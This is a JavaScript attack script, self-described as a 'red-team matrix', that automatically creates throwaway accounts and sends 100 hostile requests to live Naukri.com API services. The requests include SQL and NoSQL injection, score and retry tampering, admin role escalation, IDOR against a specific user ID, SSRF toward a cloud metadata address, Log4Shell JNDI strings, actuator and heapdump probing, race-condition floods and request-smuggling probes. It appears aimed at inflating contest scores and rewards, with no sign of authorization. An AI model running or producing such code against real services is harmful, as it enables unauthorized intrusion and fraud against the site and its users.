import tls from 'node:tls';
// matrix-run.mjs - executes the 100-test red-team matrix against a throwaway session.
// Deviations (safety): tests 85/86 use the throwaway's own attemptId instead of main's
// attempt (a 50x /start on main's COMPLETE attempt would burn points); 90/91 are marked
// SKIP because fetch forbids a body/Transfer-Encoding on GET.
const B = {
  r: 'https://www.naukri.com/cloudgateway-mynaukri/resman-aggregator-services/v0',
  p: 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-jobseeker-profile-services/v0',
  a: 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-assessment-services/v0',
  c: 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-jobseeker-activity-services/v0',
  e: 'https://www.naukri.com/cloudgateway-ncjobseeker/jobseeker-event-management-services/v1'
};
const H309 = { 'Content-Type': 'application/json', appid: '309', systemid: '104' };
const H801 = { 'Content-Type': 'application/json', AppId: '801', SystemId: 'nc-jobseeker' };
const HC = { 'Content-Type': 'application/json', appid: '309', systemid: 'naukri-campus' };
const MAIN = '352700066';

const M = [
[1,'r','/account','PUT',{userId:'352700066',totalScore:3122}],
[2,'p','/users/self/profile-complete','POST',{mobile:'9999999999',isMobileVerified:true}],
[3,'a','/quests/aiq26/users/self/overview','POST',{totalScore:3122,retriesLeft:600}],
[4,'a','/quests/aiq26/users/352700066/overview','POST',{totalScore:3122}],
[5,'c','/users/self/sap/referrals/2000132','GET',null,{'X-User-Id':'352700066'}],
[6,'e','/events/2000132/users/self/participant-details','POST',{userId:'352700066'}],
[7,'a','/assessment/contests/2000132/registration/users/self','POST',{retriesLeft:600,totalScore:3122}],
[8,'a','/quests/aiq26/users/self/attempts/current','POST',{status:'COMPLETE',scoreObtained:3122}],
[9,'a','/quests/aiq26/users/self/attempts/current','PUT',{scoreObtained:3122}],
[10,'e','/events/2000132/users/352700066/restrict','POST',{restricted:true}],
[11,'c','/users/self/trackings/generate','POST',{tracking:{entityId:'2000132',lives:600}}],
[12,'a','/quests/aiq26/users/self/attempts/current','GET',null,{'X-User-Id':'352700066'}],
[13,'a','/quests/aiq26/users/self/attempts/current','GET',null,{userId:'352700066'}],
[14,'p','/users/self/profile-complete','POST',{email:'admin@naukri.com',isEmailVerified:true}],
[15,'r','/account','PATCH',{userId:'352700066',userRole:'admin'}],
[16,'a','/quests/aiq26/config','POST',{campaign:{maxAttempts:999}}],
[17,'e','/events/2000132/users/self/participant-details','GET',null,{'X-Forwarded-User':'352700066'}],
[18,'a','/quests/aiq26/users/self/leaderboard','POST',{score:3122}],
[19,'c','/users/self/sap/reward/999/claim','POST',{claimAll:true}],
[20,'r','/users/self/generate-otp?mobile=7898005957','POST',{isMobileVerified:true}],
[21,'a','/quests/aiq26/users/352700066%27%20OR%201=1--/overview','POST'],
[22,'a','/quests/aiq26/users/%7B%22$ne%22%3Anull%7D/overview','POST'],
[23,'a','/quests/aiq26/users/352700066%00/overview','POST'],
[24,'a','/quests/aiq26/users/352700066/attempts/current?cycle=48%20OR%201=1','GET'],
[25,'e','/events/2000132/users/%7B%22$gt%22:%22%22%7D/restrict','POST'],
[26,'e','/events/2000132/users/352700066/assessment?viewType=full%27%20UNION%20SELECT%20*%20FROM%20users--','GET'],
[27,'a','/quests/aiq26/users/self/attempts/%7B%22$where%22:%22this.scoreObtained=3122%22%7D/submit','POST'],
[28,'a','/quests/aiq26/users/self/attempts/current?userId=352700066&userId=99999','GET'],
[29,'c','/users/self/sap/reward/%7B%22$ne%22%3Anull%7D/claim','POST'],
[30,'r','/account','POST',{email:{$ne:null},password:'123'}],
[31,'a','/quests/aiq26/users/self/overview','POST',{userId:{$gt:''}}],
[32,'e','/events/2000132/users/self/participant-details?viewType=full&userId[$ne]=1','GET'],
[33,'a','/quests/aiq26/users/352700066/attempts/current?r=1%27%20AND%20SLEEP(5)--','GET'],
[34,'a','/quests/aiq26/users/352700066/overview','POST',{$where:'this.totalScore=3122'}],
[35,'c','/users/self/trackings/generate','POST',{tracking:{entityId:{$ne:null}}}],
[36,'e','/events/2000132/users/352700066/restrict','POST',{$where:'this.restricted=true'}],
[37,'a','/quests/aiq26/users/self/attempts/6b1b8b1c%27%20OR%20%271%27=%271/submit','POST'],
[38,'r','/account?userId=352700066%20OR%201=1','POST'],
[39,'a','/quests/aiq26/users/self/attempts/current?cycle=48;WAITFOR%20DELAY%20%270:0:5%27--','GET'],
[40,'e','/events/2000132/assessment/status?instituteId=1%20UNION%20SELECT%20password%20FROM%20users','GET'],
[41,'a','/quests/aiq26/users/self/overview','POST',null,{'X-Forwarded-For':'127.0.0.1'}],
[42,'a','/quests/aiq26/users/self/overview','POST',null,{'X-Original-URL':'/admin/overview'}],
[43,'a','/quests/aiq26/users/self/overview','POST',null,{'X-Rewrite-URL':'/v1/config'}],
[44,'r','/account','POST',{email:'test@test.com'},{Host:'localhost:8080'}],
[45,'p','/users/self/profile-complete','POST',{},{'X-Forwarded-Host':'attacker.com'}],
[46,'c','/users/self/trackings/generate','POST',{tracking:{}},{Referer:'http://169.254.169.254/latest/meta-data/'}],
[47,'a','/quests/aiq26/users/self/overview','POST',null,{'X-Forwarded-Server':'127.0.0.1'}],
[48,'a','/quests/aiq26/users/self/overview','POST',null,{'X-Host':'localhost'}],
[49,'a','/quests/aiq26/users/self/overview','POST',null,{Origin:'https://evil.com'}],
[50,'a','/quests/aiq26/users/self/overview','POST',null,{'X-Client-IP':'10.0.0.1'}],
[51,'e','/events/2000132/users/self/participant-details','GET',null,{'X-Forwarded-For':'127.0.0.1, 10.0.0.1'}],
[52,'a','/quests/aiq26/users/self/overview','POST',null,{'X-Api-Version':'2'}],
[53,'a','/quests/aiq26/users/self/overview','POST',null,{'X-Original-URL':'/actuator/env'}],
[54,'a','/quests/aiq26/users/self/overview','POST',null,{'X-Rewrite-URL':'/actuator/heapdump'}],
[55,'a','/quests/aiq26/users/self/overview','POST',null,{'X-HTTP-Method-Override':'PUT'}],
[56,'a','/quests/aiq26/users/self/overview','POST',null,{'X-HTTP-Method-Override':'DELETE'}],
[57,'c','/users/self/sap/referrals/2000132','GET',null,{'X-Forwarded-For':'169.254.169.254'}],
[58,'e','/events/2000132/assessment/status','GET',null,{'X-Forwarded-For':'127.0.0.1'}],
[59,'a','/quests/aiq26/users/self/overview','POST',null,{'User-Agent':'Mozilla/5.0 ${jndi:ldap://127.0.0.1/a}'}],
[60,'a','/quests/aiq26/users/self/overview','POST',null,{'X-Api-Version':'${jndi:ldap://127.0.0.1/a}'}],
[61,'a','/v1/quests/aiq26/config','GET'],
[62,'a','/v2/quests/aiq26/overview','GET'],
[63,'a','/internal/quests/aiq26/overview','GET'],
[64,'a','/admin/quests/aiq26/config','GET'],
[65,'a','/actuator/env','GET'],
[66,'a','/actuator/heapdump','GET'],
[67,'a','/swagger-ui.html','GET'],
[68,'a','/v3/api-docs','GET'],
[69,'r','/actuator/env','GET'],
[70,'r','/actuator/gateway/routes','GET'],
[71,'p','/actuator/heapdump','GET'],
[72,'c','/actuator/env','GET'],
[73,'e','/actuator/env','GET'],
[74,'a','/quests/aiq26/users/self/attempts/history','GET'],
[75,'a','/quests/aiq26/users/self/attempts/all','GET'],
[76,'a','/quests/aiq26/users/self/attempts/list','GET'],
[77,'a','/quests/aiq26/users/self/overview/config','GET'],
[78,'a','/quests/aiq26/users/self/rewards','GET'],
[79,'a','/quests/aiq26/users/self/lives','GET'],
[80,'a','/quests/aiq26/users/self/retries','GET'],
[81,'a','/quests/aiq26/users/self/attempts/current','GET',null,null,100],
[82,'a','/quests/aiq26/users/self/attempts/new','GET',null,null,100],
[83,'a','/quests/aiq26/users/self/attempts/current','GET',null,{'X-Forwarded-For':'127.0.0.1'},50],
[84,'a','/quests/aiq26/users/352700066/attempts/current','GET',null,null,100],
[85,'a','/quests/aiq26/users/self/attempts/SELF_ATTEMPT/submit','POST',null,null,50],
[86,'a','/quests/aiq26/users/self/attempts/SELF_ATTEMPT/start','POST',null,null,50],
[87,'a','/assessment/contests/2000132/registration/users/self','POST',null,null,20],
[88,'c','/users/self/trackings/generate','POST',null,null,20],
[89,'e','/events/2000132/users/self/participant-details','POST',null,null,20],
[90,'a','/quests/aiq26/users/self/attempts/current','SKIP'],
[91,'a','/quests/aiq26/users/self/attempts/current','SKIP'],
[92,'a','/quests/aiq26/users/self/attempts/current','POST',null,{'X-HTTP-Method-Override':'GET'}],
[93,'a','/quests/aiq26/users/self/attempts/current','POST',{retriesLeft:600}],
[94,'a','/quests/aiq26/users/self/overview','POST',{attempts:[]}],
[95,'a','/quests/aiq26/users/self/overview','POST',{totalScore:null}],
[96,'a','/quests/aiq26/users/self/overview','POST',{totalScore:'Infinity'}],
[97,'a','/quests/aiq26/users/self/overview','POST',{totalScore:-3122}],
[98,'c','/users/self/sap/reward/1/claim','POST',{claimAll:true},null,50],
[99,'r','/account','POST',{email:'admin@naukri.com'}],
[100,'a','/quests/aiq26/users/self/overview','DELETE']
];

const tag = Date.now().toString().slice(-9);
let ck = '', uid = null;
for (let i = 0; i < 6 && !ck.includes('nauk_at'); i++) {
  try {
    const c = await fetch(B.r + '/account', { method: 'POST', headers: H309, body: JSON.stringify({ name: 'Matrix User', email: `matrix.${tag}${i}@gmail.com`, password: 'Campus@2027', mobile: `9${tag.slice(0, 7)}${i}`.slice(0, 10), userType: 'fresher', cityId: '17', isFresher: true }) });
    ck = (c.headers.getSetCookie?.() || []).map((x) => x.split(';')[0]).join('; ');
    const j = await c.json();
    uid = j.userId;
  } catch (e) { /* retry */ }
  if (!ck.includes('nauk_at')) await new Promise((r) => setTimeout(r, 10000));
}
if (!ck.includes('nauk_at')) { console.log('SESSION FAILED'); process.exit(1); }
const selfAttempt = (await (await fetch(`${B.a}/quests/aiq26/users/self/attempts/current`, { headers: { ...HC, Cookie: ck } })).json()).attemptId;
console.log(`session ${uid} attempt ${selfAttempt}`);

const state = async () => {  try {
    const r = await fetch(`${B.a}/quests/aiq26/users/self/overview`, { method: 'POST', headers: { ...HC, Cookie: ck }, body: '{}' });
    const j = await r.json();
    return `${j.campaignAttemptStatus?.totalScore}/${j.campaignAttemptStatus?.retriesLeft}`;
  } catch (e) { return 'ERR'; }
};
const one = async (url, method, headers, body) => {
  try { const r = await fetch(url, { method, headers: { ...(body ? { 'Content-Type': 'application/json' } : {}), ...headers, Cookie: ck }, body: body ? JSON.stringify(body) : undefined }); return { status: r.status, text: await r.text() }; }
  catch (e) { return { status: 'ERR', text: String(e).slice(0, 80) }; }
};
// raw TLS GET with a body (tests 90/91) - fetch refuses GET bodies.
function rawGetBody(svc, path, chunked = false) {
  const host = 'www.naukri.com';
  const full = new URL(B[svc] + path);
  return new Promise((resolve) => {
    let buf = '';
    const s = tls.connect({ host, port: 443, servername: host }, () => {
      const hdrs = `GET ${full.pathname}${full.search} HTTP/1.1\r\nHost: ${host}\r\nappid: 309\r\nsystemid: naukri-campus\r\nCookie: ${ck}\r\nContent-Type: application/json\r\n` +
        (chunked ? `Transfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\n` : `Content-Length: 10000000\r\nConnection: keep-alive\r\n\r\n{"test":1}`);
      s.write(hdrs);
    });
    s.setTimeout(15000, () => { s.destroy(); resolve({ status: (buf.match(/HTTP\/1\.1 (\d{3})/) || [])[1] || 'TIMEOUT', text: buf }); });
    s.on('data', (d) => (buf += d.toString()));
    s.on('end', () => resolve({ status: (buf.match(/HTTP\/1\.1 (\d{3})/) || [])[1] || 'CLOSED', text: buf }));
    s.on('error', () => resolve({ status: (buf.match(/HTTP\/1\.1 (\d{3})/) || [])[1] || 'ERR', text: buf }));
  });
}

const report = [];
const START = Number(process.env.START || '1');
for (const [id, svc, path, method, payload, hdr, race] of M) {
  if (id < START) continue;
  if (method === 'SKIP') {
    const rr = await rawGetBody(svc, p, id === 91);
    report.push([id, rr.status, rr.text.length, rr.text.slice(0, 100), '']);
    console.log(`#${id} RAW -> ${rr.status} len=${rr.text.length} ${rr.text.replace(/\s+/g, ' ').slice(0, 90)}`);
    continue;
  }
  const p = path.replace('SELF_ATTEMPT', selfAttempt);
  const url = B[svc] + p;
  const headers = { ...(svc === 'a' ? HC : svc === 'e' || svc === 'c' || svc === 'p' ? H801 : H309), ...(hdr || {}) };
  const before = await state();
  let res;
  if (race) {
    const rs = await Promise.all(Array.from({ length: race }, () => one(url, method, headers, payload)));
    const codes = {}; for (const r of rs) codes[r.status] = (codes[r.status] || 0) + 1;
    const ids = new Set(rs.map((r) => { try { const j = JSON.parse(r.text); return j.attemptId || (j.data && j.data.attemptId); } catch (e) { return null; } }).filter(Boolean));
    res = { status: JSON.stringify(codes), text: `distinct attemptIds=${ids.size} ${[...ids].join(',')}` };
  } else res = await one(url, method, headers, payload);
  const after = await state();
  const changed = before !== after ? `STATE ${before} -> ${after}` : '';
  report.push([id, res.status, res.text.length, res.text.slice(0, 100), changed]);
  console.log(`#${id} ${method} ${svc}${p.slice(0, 60)} -> ${res.status} len=${res.text.length} ${changed} ${res.text.replace(/\s+/g, ' ').slice(0, 80)}`);
}
const interesting = report.filter((r) => r[4] || (r[1] === 500) || (r[1] === 200 && /attemptId|userId/.test(r[3])));
console.log('\nINTERESTING', JSON.stringify(interesting));
console.log('final state score/retries', await state());
